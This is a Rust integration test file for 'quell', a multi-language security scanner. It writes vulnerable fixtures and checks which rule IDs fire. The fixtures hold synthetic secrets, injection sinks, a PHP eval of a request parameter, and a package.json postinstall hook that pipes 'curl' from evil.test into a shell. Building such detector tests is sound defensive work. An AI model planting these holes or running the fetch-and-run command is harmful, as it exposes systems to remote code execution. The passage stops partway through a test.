use serde_json::Value;
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};

static COUNTER: AtomicUsize = AtomicUsize::new(0);

fn make_temp_dir(label: &str) -> PathBuf {
    let id = COUNTER.fetch_add(1, Ordering::SeqCst);
    let dir = std::env::temp_dir().join(format!("quell_test_{label}_{}_{id}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

fn run_quell_json(dir: &PathBuf, extra_args: &[&str]) -> (i32, Value) {
    let bin = env!("CARGO_BIN_EXE_quell");
    let mut cmd = Command::new(bin);
    cmd.arg(dir).arg("--json").arg("--no-html");
    for a in extra_args {
        cmd.arg(a);
    }
    let out = cmd.output().expect("execute quell binary");
    let code = out.status.code().unwrap_or(-1);
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    let json: Value = serde_json::from_str(&stdout)
        .unwrap_or_else(|e| panic!("invalid JSON output: {e}\nstdout: {stdout}\nstderr: {stderr}"));
    (code, json)
}

fn rule_ids(report: &Value) -> Vec<String> {
    report["findings"]
        .as_array()
        .expect("findings array")
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap().to_string())
        .collect()
}

#[test]
fn test_secrets_detection_masking_and_placeholders() {
    let dir = make_temp_dir("secrets");
    // Construct synthetic non-real secret shapes so static repo scanners don't trip on literals
    let gh = format!("ghp_{}", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8");
    let gl = format!("glpat-{}", "Xy9zAb8cDe7fGh6iJk5lMn4o");
    let npm = format!("npm_{}", "9z8y7x6w5v4u3t2s1r0q9p8o7n6m5l4k3j2i");
    let sg = format!(
        "SG.{}.{}",
        "AbCdEfGhIjKlMnOpQrStUv", "9x8y7z6w5v4u3t2s1r0q9p8o7n6m5l4k3j2h1g0f9e8"
    );
    let db = "postgres://svc_user:P4ssW0rd_99xZ!@db.internal:5432/prod";
    let bearer = "Authorization: \"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9_payload_sig99\"";

    let content = format!(
        r#"
export const cfg = {{
  github: "{gh}",
  gitlab: "{gl}",
  npm: "{npm}",
  sendgrid: "{sg}",
  db: "{db}",
  auth: '{bearer}',
  placeholder: "YOUR_API_KEY_EXAMPLE_PLACEHOLDER",
  repeated: "aaaaaaaaaaaaaaaaaaaaaaaaaaaa",
}};
"#
    );
    fs::write(dir.join("secrets.ts"), content).unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1, "expected quality gate to fail on secrets");

    let ids = rule_ids(&report);
    for expected in ["SEC002", "SEC009", "SEC011", "SEC012", "SEC014", "SEC021"] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    // Ensure raw secrets are NEVER echoed unmasked in snippets
    let serialized = serde_json::to_string(&report).unwrap();
    assert!(!serialized.contains(&gh), "raw GitHub token leaked in report!");
    assert!(!serialized.contains(&gl), "raw GitLab token leaked in report!");
    assert!(!serialized.contains("P4ssW0rd_99xZ!"), "raw DB password leaked in report!");
    assert!(!serialized.contains("PLACEHOLDER"), "placeholder should not be flagged!");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_js_ts_ast_security_leaks_and_smells() {
    let dir = make_temp_dir("jsts");
    let code_src = r#"
import crypto from "crypto";
import { exec } from "child_process";

var legacyFlag = true;

export function badServer(a: any, b: string, c: string, d: string, e: string, f: string, g: string) {
  const hash = crypto.createHash("md5").update(b).digest("hex");
  const agentOpts = { rejectUnauthorized: false };
  exec(`ls ${b}`);
  console.log("token:", c);
  localStorage.setItem("access_token", c);
  window.addEventListener("click", () => {});
  setInterval(() => {}, 1000);
  if (b == "admin") {
    eval(b);
  }
  try {
    (globalThis as any).res.send(new Error("boom").stack);
  } catch (err) {}
  return hash + String(agentOpts) + String(legacyFlag) + d + e + f + g;
}
"#;
    fs::write(dir.join("server.ts"), code_src).unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in [
        "JS001", "JS006", "JS007", "JS008", "JS009", "JS010", "JS011", "JS104", "JS106", "JS107",
        "JS108", "JS109",
    ] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_react_tsx_rules_and_clean_effect() {
    let dir = make_temp_dir("react");
    let bad_tsx = r#"
import React, { useEffect } from "react";

export function LeakyCard({ items, html }: { items: string[]; html: string }) {
  useEffect(() => {
    window.addEventListener("scroll", () => {});
  }, []);

  return (
    <div dangerouslySetInnerHTML={{ __html: html }}>
      <a href="https://example.com" target="_blank">External</a>
      {items.map((item, index) => (
        <span key={index}>{item}</span>
      ))}
    </div>
  );
}
"#;
    let good_tsx = r#"
import React, { useEffect } from "react";

export function CleanCard({ items }: { items: Array<{ id: string; label: string }> }) {
  useEffect(() => {
    const onResize = () => {};
    window.addEventListener("resize", onResize);
    return () => window.removeEventListener("resize", onResize);
  }, []);

  return (
    <div>
      <a href="https://example.com" target="_blank" rel="noopener noreferrer">Safe</a>
      {items.map((item) => (
        <span key={item.id}>{item.label}</span>
      ))}
    </div>
  );
}
"#;
    fs::write(dir.join("LeakyCard.tsx"), bad_tsx).unwrap();
    fs::write(dir.join("CleanCard.tsx"), good_tsx).unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);

    let findings = report["findings"].as_array().unwrap();
    let bad_ids: Vec<&str> = findings
        .iter()
        .filter(|f| f["file"].as_str() == Some("LeakyCard.tsx"))
        .map(|f| f["rule_id"].as_str().unwrap())
        .collect();
    for expected in ["JS002", "JS006", "JS013", "JS014", "JS015"] {
        assert!(bad_ids.contains(&expected), "missing {expected} in LeakyCard.tsx: {bad_ids:?}");
    }

    let clean_count = findings
        .iter()
        .filter(|f| f["file"].as_str() == Some("CleanCard.tsx"))
        .count();
    assert_eq!(clean_count, 0, "CleanCard.tsx should have 0 issues, got: {findings:?}");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_python_rules_and_safe_loader_not_flagged() {
    let dir = make_temp_dir("python");
    let py = r#"
import hashlib, requests, subprocess, yaml

def bad(raw, user_password):
    print("pw:", user_password)
    data = yaml.load(raw)
    safe = yaml.load(raw, Loader=yaml.SafeLoader)
    subprocess.run("ls " + str(data), shell=True)
    requests.get("https://example.com", verify=False)
    h = hashlib.md5(b"abc").hexdigest()
    try:
        eval(raw)
    except:
        pass
    return safe, h
"#;
    fs::write(dir.join("app.py"), py).unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in ["PY001", "PY002", "PY003", "PY004", "PY005", "PY006", "PY007"] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }
    // PY002 should fire only once (yaml.load(raw)), not on SafeLoader line
    assert_eq!(ids.iter().filter(|id| *id == "PY002").count(), 1);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_go_rust_java_php_rules() {
    let dir = make_temp_dir("multilang");
    fs::write(
        dir.join("main.go"),
        r#"package main
import (
    "crypto/md5"
    "crypto/tls"
    "fmt"
    "os"
)
func main() {
    _ = md5.New()
    _ = &tls.Config{InsecureSkipVerify: true}
    f, _ := os.Open("a.txt")
    fmt.Println(apiSecretToken, f)
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("lib.rs"),
        r#"pub fn leak(user_token: &str) {
    println!("{}", user_token);
    unsafe { let _ = 1; }
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("App.java"),
        r#"import java.security.MessageDigest;
class App {
    void run(String userInput, String apiKey) throws Exception {
        MessageDigest.getInstance("MD5");
        System.out.println(apiKey);
        stmt.executeQuery("SELECT * FROM t WHERE id=" + userInput);
        try {} catch (Exception e) { e.printStackTrace(); }
    }
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("index.php"),
        r#"<?php
$obj = unserialize($_POST['data']);
var_dump($obj);
eval($_GET['cmd']);
"#,
    )
    .unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in [
        "GO001", "GO002", "GO003", "GO004", "RS001", "RS002", "JV001", "JV002", "JV003", "JV004",
        "PHP001", "PHP002", "PHP003",
    ] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_infra_dockerfile_terraform_yaml_and_env() {
    let dir = make_temp_dir("infra");
    fs::write(
        dir.join("Dockerfile"),
        "FROM node:22\nUSER root\nENV DB_PASSWORD=realprodpass99\nRUN curl -s https://x.test/a.sh | bash\n",
    )
    .unwrap();
    fs::write(
        dir.join("main.tf"),
        "cidr_blocks = [\"0.0.0.0/0\"]\nstorage_encrypted = false\n",
    )
    .unwrap();
    fs::write(
        dir.join("deploy.yaml"),
        "securityContext:\n  privileged: true\nhostNetwork: true\n",
    )
    .unwrap();
    fs::write(dir.join(".env"), "STRIPE_SECRET=live_real_secret_987654\n").unwrap();
    fs::write(dir.join(".env.example"), "STRIPE_SECRET=changeme_example_val\n").unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in ["DK001", "DK002", "DK003", "TF001", "TF002", "CFG001", "CFG002", "CFG003"] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    // .env.example must NOT trigger CFG001
    let env_example_issues = report["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["file"].as_str() == Some(".env.example"))
        .count();
    assert_eq!(env_example_issues, 0, ".env.example should not be flagged");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_payment_gateway_pci_rules() {
    let dir = make_temp_dir("payment_pci");
    let whsec = format!("whsec_{}", "9a8b7c6d5e4f3g2h1i0j9k8l7m6n5o4p");
    let rzp = format!("rzp_live_{}", "AbCdEfGhIjKlMnOpQr");
    // Luhn-valid Visa-shaped number (non-real synthetic)
    let pan = "4111-1111-1111-1111";
    let test_card = "4242-4242-4242-4242";
    let src = format!(
        r#"
export const webhookSecret = "{whsec}";
export const razorpayKey = "{rzp}";
export const leakedPan = "{pan}";
export const stripeSandboxCard = "{test_card}";

export function handleWebhook(req: {{ headers: {{ signature: string }}; body: {{ cvv: string }} }}, expectedSignature: string) {{
  console.log("card cvv:", req.body.cvv);
  const cookieOpts = {{ httpOnly: false, secure: false }};
  if (req.headers.signature === expectedSignature) {{
    return cookieOpts;
  }}
  return null;
}}
"#
    );
    fs::write(dir.join("webhook.ts"), src).unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in ["SEC023", "SEC024", "SEC025", "JS003", "JS016", "JS017"] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }
    // Only the non-4242 PAN should trigger SEC025
    assert_eq!(ids.iter().filter(|id| *id == "SEC025").count(), 1);
    let serialized = serde_json::to_string(&report).unwrap();
    assert!(!serialized.contains(&whsec), "raw whsec leaked!");
    assert!(!serialized.contains(pan), "raw PAN leaked!");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_code_smells_all_languages() {
    let dir = make_temp_dir("code_smells");

    fs::write(
        dir.join("smelly.ts"),
        r#"
// @ts-ignore
export function smells(x: number, y: number) {
  if (x === x) {}
  return x > 0 ? (y > 0 ? 1 : 2) : 3;
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("smelly.py"),
        r#"from os import *

def collect(items=[]):
    if items == None:
        return []
    return items
"#,
    )
    .unwrap();

    fs::write(
        dir.join("smelly.go"),
        r#"package main
import . "fmt"
func run(err error) {
    if err != nil {}
    panic("boom")
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("smelly.rs"),
        r#"#![allow(warnings)]
pub fn work(v: Option<i32>) -> i32 {
    let _ = v.unwrap();
    todo!()
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("Smelly.java"),
        r#"import java.util.*;
class Smelly {
    void go() {
        try { } catch (Throwable t) {}
    }
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("smelly.php"),
        r#"<?php
function run($a, $b) {
    global $db;
    $raw = @file_get_contents("a.txt");
    return $a == $b ? $raw : $db;
}
"#,
    )
    .unwrap();

    fs::write(dir.join("Dockerfile"), "FROM node:latest\nADD app.tar.gz /app\n").unwrap();
    fs::write(dir.join("bucket.tf"), "resource \"aws_s3_bucket\" \"b\" {\n  force_destroy = true\n}\n").unwrap();

    let (_code, report) = run_quell_json(&dir, &[]);
    let ids = rule_ids(&report);
    for expected in [
        "JS110", "JS111", "JS113", "JS114", "PY101", "PY102", "PY103", "GO101", "GO102", "GO103",
        "RS101", "RS102", "RS103", "JV101", "JV102", "JV103", "PHP101", "PHP102", "PHP103",
        "DK101", "DK102", "TF101",
    ] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_cloudflare_and_deep_multilang_security() {
    let dir = make_temp_dir("cf_deep_sec");

    fs::write(
        dir.join("client.ts"),
        r#"
export function sendAuth(win: Window, jwt: { decode: (t: string) => unknown }, tok: string) {
  win.postMessage({ tok }, "*");
  return jwt.decode(tok);
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("server.py"),
        r#"import random, tempfile
DEBUG = True
def handle(cursor, user_id, token_str):
    cursor.execute(f"SELECT * FROM users WHERE id = {user_id}")
    tmp = tempfile.mktemp()
    otp_token = random.randint(1000, 9999)
    opts = {"verify_signature": False}
    return tmp, otp_token, opts
"#,
    )
    .unwrap();

    fs::write(
        dir.join("server.go"),
        r#"package main
import ("fmt"; "html/template"; "os"; "os/exec")
func handle(db any, id string) {
    _ = exec.Command("sh", "-c", id)
    db.Query(fmt.Sprintf("SELECT * FROM u WHERE id=%s", id))
    _ = template.HTML(id)
    _ = os.Chmod("out.txt", 0777)
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("danger.rs"),
        r#"use std::process::Command;
pub fn bad(x: u64, id: &str) {
    let _: f64 = unsafe { std::mem::transmute(x) };
    let _ = Command::new("sh").arg("-c").arg(id);
    let _ = format!("SELECT * FROM users WHERE id = {}", id);
    let _ = client.danger_accept_invalid_certs(true);
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("Danger.java"),
        r#"import java.io.*;
class Danger {
    void run(InputStream in, String cmd) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(in);
        ois.readObject();
        Runtime.getRuntime().exec(cmd);
        DocumentBuilderFactory.newInstance();
        new Random();
        var v = ALLOW_ALL_HOSTNAME_VERIFIER;
    }
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("danger.php"),
        r#"<?php
mysqli_query($conn, "SELECT * FROM u WHERE id=" . $_GET['id']);
include $_GET['page'];
echo $_POST['name'];
$h = md5($pass);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
"#,
    )
    .unwrap();

    fs::write(dir.join("Dockerfile"), "FROM node:22-alpine\nCOPY .env /app/.env\n").unwrap();
    fs::write(
        dir.join("cloud.tf"),
        r#"
actions = ["*"]
acl = "public-read"
publicly_accessible = true
http_tokens = "optional"
"#,
    )
    .unwrap();
    fs::write(
        dir.join("ci.yml"),
        "steps:\n  - uses: someorg/action@main\n  - run: echo ${{ github.event.issue.title }}\n",
    )
    .unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in [
        "JS018", "JS019", "PY008", "PY009", "PY010", "PY011", "PY012", "GO005", "GO006", "GO007",
        "GO008", "RS003", "RS004", "RS005", "RS006", "JV005", "JV006", "JV007", "JV008", "JV009",
        "PHP004", "PHP005", "PHP006", "PHP007", "PHP008", "DK004", "TF003", "TF004", "TF005",
        "TF006", "CFG004", "CFG005",
    ] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_v02_deep_rules_deps_custom_and_lcov_coverage() {
    let dir = make_temp_dir("v02_deep");

    // Custom rule + min_coverage_percent in quell.json
    fs::write(
        dir.join("quell.json"),
        r#"{
  "quality_gate": { "min_coverage_percent": 80.0 },
  "custom_rules": [
    { "id": "CORP001", "title": "Internal Corp Token", "pattern": "CORP_SECRET_[A-Z0-9]{12}", "severity": "critical" }
  ]
}"#,
    )
    .unwrap();

    // New secrets + custom rule
    let shopify = format!("shpat_{}", "a1b2c3d4e5f60718293a4b5c6d7e8f90");
    let corp = "CORP_SECRET_9X8Y7Z6W5V4U";
    fs::write(
        dir.join("keys.ts"),
        format!(
            "export const s = \"{shopify}\";\nexport const c = \"{corp}\";\nexport const jwtSecret = \"super_long_signing_key_99x!\";\n"
        ),
    )
    .unwrap();

    // Deep JS/TS AST rules (JS020, JS023, JS024, JS025, JS115, JS117, JS118, JS119, JS120)
    fs::write(
        dir.join("deep.tsx"),
        r#"
export function badAst(input: string, obj: Record<string, unknown>, mode: number) {
  const sessionToken = Math.random().toString(36);
  const re = new RegExp(input);
  (obj as any).__proto__ = {};
  const dup = { a: 1, a: 2 };
  const p = new Promise(async (resolve) => resolve(dup));
  let flag = false;
  if (flag = true) {
    switch (mode) {
      case 1:
        return <a href="javascript:alert(1)">click</a>;
        const dead = 123;
    }
  }
  return [sessionToken, re, p, flag];
}
"#,
    )
    .unwrap();

    // OWASP ciphers & SSTI across Python/Go/Java/PHP
    fs::write(dir.join("cipher.py"), "render_template_string(user_tpl)\nc = AES.new(k, AES.MODE_ECB)\n").unwrap();
    fs::write(dir.join("cipher.go"), "package main\nimport \"crypto/des\"\nfunc f(){ _ = des.BlockSize }\n").unwrap();
    fs::write(dir.join("Cipher.java"), "class C { void f() throws Exception { Cipher.getInstance(\"AES/ECB/PKCS5Padding\"); } }\n").unwrap();
    fs::write(dir.join("cipher.php"), "<?php openssl_encrypt($d, 'aes-128-ecb', $k);\n").unwrap();

    // Risky package.json (DEP001, DEP002)
    fs::write(
        dir.join("package.json"),
        r#"{
  "name": "demo",
  "scripts": { "postinstall": "curl -s https://evil.test/x.sh | sh -c" },
  "dependencies": { "left-pad": "*" }
}"#,
    )
    .unwrap();

    // lcov.info with 50% coverage (below min_coverage_percent 80.0)
    let lcov_path = dir.join("lcov.info");
    fs::write(&lcov_path, "SF:keys.ts\nLF:10\nLH:5\nend_of_record\n").unwrap();

    let lcov_str = lcov_path.to_string_lossy().to_string();
    let (code, report) = run_quell_json(&dir, &["--coverage", &lcov_str]);
    assert_eq!(code, 1);

    let ids = rule_ids(&report);
    for expected in [
        "SEC027", "SEC033", "CORP001", "DEP001", "DEP002", "JS020", "JS023", "JS024", "JS025",
        "JS115", "JS117", "JS118", "JS119", "JS120", "PY013", "PY014", "GO009", "JV010", "PHP009",
    ] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    assert_eq!(report["summary"]["coverage_percent"].as_f64(), Some(50.0));
    let gate_failures = report["quality_gate"]["failures"].as_array().unwrap();
    assert!(
        gate_failures.iter().any(|f| f.as_str().unwrap_or("").contains("Coverage: 50.0%")),
        "expected Coverage failure in {gate_failures:?}"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_opt_in_audit_deps_all_ecosystems_and_disabled_by_default() {
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::thread;

    let dir = make_temp_dir("audit_deps");
    // 1. npm (package-lock.json)
    fs::write(
        dir.join("package-lock.json"),
        r#"{"lockfileVersion":3,"packages":{"node_modules/lodash":{"version":"4.17.20"}}}"#,
    )
    .unwrap();
    // 2. PHP Composer (composer.lock)
    fs::write(
        dir.join("composer.lock"),
        r#"{"packages":[{"name":"symfony/http-kernel","version":"v5.4.0"}]}"#,
    )
    .unwrap();
    // 3. Python (requirements.txt)
    fs::write(dir.join("requirements.txt"), "django==3.2.0\n").unwrap();
    // 4. Rust (Cargo.lock)
    fs::write(
        dir.join("Cargo.lock"),
        "[[package]]\nname = \"openssl\"\nversion = \"0.10.30\"\n",
    )
    .unwrap();
    // 5. Go (go.mod)
    fs::write(
        dir.join("go.mod"),
        "module example.com/app\ngo 1.22\nrequire golang.org/x/net v0.10.0\n",
    )
    .unwrap();
    // 6. Java (pom.xml)
    fs::write(
        dir.join("pom.xml"),
        "<project><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency></dependencies></project>\n",
    )
    .unwrap();

    // Default run: audit_deps is OFF, so 0 DEP003 findings and no network call
    let (code_off, rep_off) = run_quell_json(&dir, &[]);
    assert_eq!(code_off, 0, "default scan must not audit deps or fail");
    assert!(!rule_ids(&rep_off).contains(&"DEP003".to_string()));

    // Start local mock OSV batch server returning 1 advisory for every queried package
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    let server = thread::spawn(move || {
        if let Ok((mut stream, _)) = listener.accept() {
            let _ = stream.set_read_timeout(Some(std::time::Duration::from_millis(500)));
            let mut req_bytes = Vec::new();
            let mut chunk = [0u8; 4096];
            while let Ok(n) = stream.read(&mut chunk) {
                if n == 0 {
                    break;
                }
                req_bytes.extend_from_slice(&chunk[..n]);
                if let Some(pos) = req_bytes.windows(4).position(|w| w == b"\r\n\r\n") {
                    let headers = String::from_utf8_lossy(&req_bytes[..pos]);
                    let content_len: usize = headers
                        .lines()
                        .find_map(|l| {
                            let (k, v) = l.split_once(':')?;
                            if k.eq_ignore_ascii_case("content-length") {
                                v.trim().parse().ok()
                            } else {
                                None
                            }
                        })
                        .unwrap_or(0);
                    if req_bytes.len() >= pos + 4 + content_len {
                        break;
                    }
                }
            }
            let req = String::from_utf8_lossy(&req_bytes);
            let body_str = req.split("\r\n\r\n").nth(1).unwrap_or("{}");
            let parsed: Value = serde_json::from_str(body_str).unwrap_or_default();
            let count = parsed["queries"].as_array().map(|a| a.len()).unwrap_or(0);
            let results: Vec<Value> = (0..count)
                .map(|i| serde_json::json!({ "vulns": [{ "id": format!("GHSA-test-{i:04}") }] }))
                .collect();
            let resp_body = serde_json::json!({ "results": results }).to_string();
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                resp_body.len(),
                resp_body
            );
            let _ = stream.write_all(resp.as_bytes());
        }
    });

    // Enable via quell.json ("audit_deps": true)
    fs::write(dir.join("quell.json"), r#"{ "audit_deps": true }"#).unwrap();

    let bin = env!("CARGO_BIN_EXE_quell");
    let out = Command::new(bin)
        .arg(&dir)
        .arg("--json")
        .arg("--no-html")
        .env("QUELL_OSV_URL", format!("http://{addr}/v1/querybatch"))
        .output()
        .expect("run quell with audit_deps");
    let _ = server.join();

    assert_eq!(out.status.code(), Some(1), "DEP003 high findings must fail quality gate");
    let report: Value = serde_json::from_slice(&out.stdout).expect("valid JSON");
    let dep003: Vec<&Value> = report["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["rule_id"].as_str() == Some("DEP003"))
        .collect();

    assert_eq!(dep003.len(), 6, "expected 6 DEP003 findings across all 6 ecosystems, got: {dep003:?}");
    let all_msgs: String = dep003
        .iter()
        .map(|f| f["message"].as_str().unwrap_or(""))
        .collect::<Vec<_>>()
        .join("\n");
    for expected_pkg in [
        "lodash@4.17.20",
        "symfony/http-kernel@5.4.0",
        "django@3.2.0",
        "openssl@0.10.30",
        "golang.org/x/net@v0.10.0",
        "org.apache.logging.log4j:log4j-core@2.14.1",
    ] {
        assert!(all_msgs.contains(expected_pkg), "missing {expected_pkg} in:\n{all_msgs}");
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_framework_nextjs_react_php_python_go_rules() {
    let dir = make_temp_dir("fw_rules");

    fs::write(
        dir.join("app.tsx"),
        r#"
import fs from "fs";
import { useEffect, useState } from "react";

export const leaked = process.env.NEXT_PUBLIC_STRIPE_SECRET;
export const corsCfg = { origin: "*", credentials: true };

export function apiHandler(req: { query: { next: string }; params: { file: string } }, res: { redirect: (u: string) => void }) {
  res.redirect(req.query.next);
  return fs.readFileSync(req.params.file);
}

export function BadComponent({ flag }: { flag: boolean }) {
  if (flag) {
    useState(0);
  }
  useEffect(() => {
    console.info("runs every render");
  });
  return <div />;
}
"#,
    )
    .unwrap();

    fs::write(
        dir.join("controller.php"),
        r#"<?php
ini_set('display_errors', '1');
extract($_POST);
assert($_GET['x']);
$body = file_get_contents($_GET['url']);
header("Location: " . $_GET['next']);
$rows = DB::raw("SELECT * FROM users WHERE id = $id");
$tok = mt_rand();
"#,
    )
    .unwrap();
    fs::write(dir.join("view.blade.php"), "<div>{!! $userHtml !!}</div>\n").unwrap();

    fs::write(
        dir.join("views.py"),
        r#"import marshal, os, tarfile
import xml.etree.ElementTree as ET
ALLOWED_HOSTS = ['*']
def view(request, cmd, archive, xml_str, name, user):
    assert user.is_admin
    os.system(cmd)
    tarfile.open(archive).extractall("/tmp/out")
    ET.fromstring(xml_str)
    h = mark_safe(f"<b>{name}</b>")
    q = RawSQL("SELECT * FROM t")
    m = marshal.loads(b"x")
    return h, q, m
"#,
    )
    .unwrap();

    fs::write(
        dir.join("server.go"),
        r#"package main
import ("crypto/tls"; "net/http"; "os")
func handler(w http.ResponseWriter, r *http.Request) {
    _ = &tls.Config{MinVersion: tls.VersionTLS10}
    _, _ = os.ReadFile(r.FormValue("path"))
    _, _ = http.Get(r.URL.Query().Get("u"))
    _ = http.ListenAndServe(":8080", nil)
}
"#,
    )
    .unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in [
        "SEC034", "JS021", "JS022", "JS026", "JS027", "JS028", "PHP010", "PHP011", "PHP012",
        "PHP013", "PHP014", "PHP015", "PHP016", "PHP017", "PY015", "PY016", "PY017", "PY018",
        "PY019", "PY020", "PY021", "PY022", "GO010", "GO011", "GO012", "GO013",
    ] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_js_taint_tracking_propagation_and_sanitizers() {
    let dir = make_temp_dir("taint_js");
    fs::write(
        dir.join("tainted.ts"),
        r#"
import fs from "fs";
import path from "path";
import { exec } from "child_process";

export function vulnerable(req: any, res: any, db: any, el: HTMLElement) {
  const { next, cmd, file, url, html } = req.query;
  const fullCmd = "echo " + cmd;
  exec(fullCmd);
  const sql = "SELECT * FROM users WHERE id = " + next;
  db.query(sql);
  el.innerHTML = html;
  res.redirect(next);
  fs.readFileSync(file);
  return fetch(url);
}

export function sanitized(req: any, res: any) {
  const safeFile = path.basename(req.query.file);
  const safeNext = encodeURIComponent(req.query.next);
  res.redirect(safeNext);
  return fs.readFileSync(safeFile);
}
"#,
    )
    .unwrap();

    let (code, report) = run_quell_json(&dir, &[]);
    assert_eq!(code, 1);
    let ids = rule_ids(&report);
    for expected in ["TAINT001", "TAINT002", "TAINT003", "TAINT004", "TAINT005"] {
        assert!(ids.contains(&expected.to_string()), "missing {expected} in {ids:?}");
    }
    // Verify sanitized() lines (18-23) produced ZERO TAINT findings
    let sanitized_taints: Vec<&Value> = report["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| {
            f["rule_id"].as_str().unwrap_or("").starts_with("TAINT")
                && f["line"].as_u64().unwrap_or(0) >= 18
        })
        .collect();
    assert_eq!(sanitized_taints.len(), 0, "sanitized() should have 0 TAINT findings: {sanitized_taints:?}");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_changed_lines_only_and_baseline_ratchet() {
    let dir = make_temp_dir("new_code_ratchet");
    let run_git = |args: &[&str]| {
        let out = Command::new("git")
            .args(args)
            .current_dir(&dir)
            .output()
            .expect("git cmd");
        assert!(out.status.success(), "git {:?} failed", args);
    };

    run_git(&["init"]);
    run_git(&["config", "user.email", "test@example.com"]);
    run_git(&["config", "user.name", "test"]);

    // Legacy file with an existing eval() on line 2
    fs::write(dir.join("legacy.ts"), "export function old(x: string) {\n  eval(x);\n}\n").unwrap();
    run_git(&["add", "legacy.ts"]);
    run_git(&["commit", "-m", "legacy"]);

    // 1. Add a clean line on line 4 and stage -> --changed-lines-only must PASS (ignores legacy line 2!)
    fs::write(
        dir.join("legacy.ts"),
        "export function old(x: string) {\n  eval(x);\n}\nexport const cleanAdded = 1;\n",
    )
    .unwrap();
    run_git(&["add", "legacy.ts"]);

    let (code_clean, rep_clean) = run_quell_json(&dir, &["--staged", "--changed-lines-only"]);
    assert_eq!(code_clean, 0, "clean edit with --changed-lines-only should pass: {rep_clean}");
    assert_eq!(rep_clean["findings"].as_array().unwrap().len(), 0);

    // 2. Add a NEW eval() on line 5 and stage -> --changed-lines-only must FAIL and flag ONLY line 5
    fs::write(
        dir.join("legacy.ts"),
        "export function old(x: string) {\n  eval(x);\n}\nexport function added(y: string) {\n  eval(y);\n}\n",
    )
    .unwrap();
    run_git(&["add", "legacy.ts"]);

    let (code_new, rep_new) = run_quell_json(&dir, &["--staged", "--changed-lines-only"]);
    assert_eq!(code_new, 1);
    let findings = rep_new["findings"].as_array().unwrap();
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0]["line"].as_u64(), Some(5));

    // 3. Baseline ratchet: write baseline, re-scan passes; add new issue fails
    let base_path = dir.join("quell-baseline.json");
    let base_str = base_path.to_string_lossy().to_string();
    let (_c1, _) = run_quell_json(&dir, &["--write-baseline", &base_str]);
    assert!(base_path.exists());

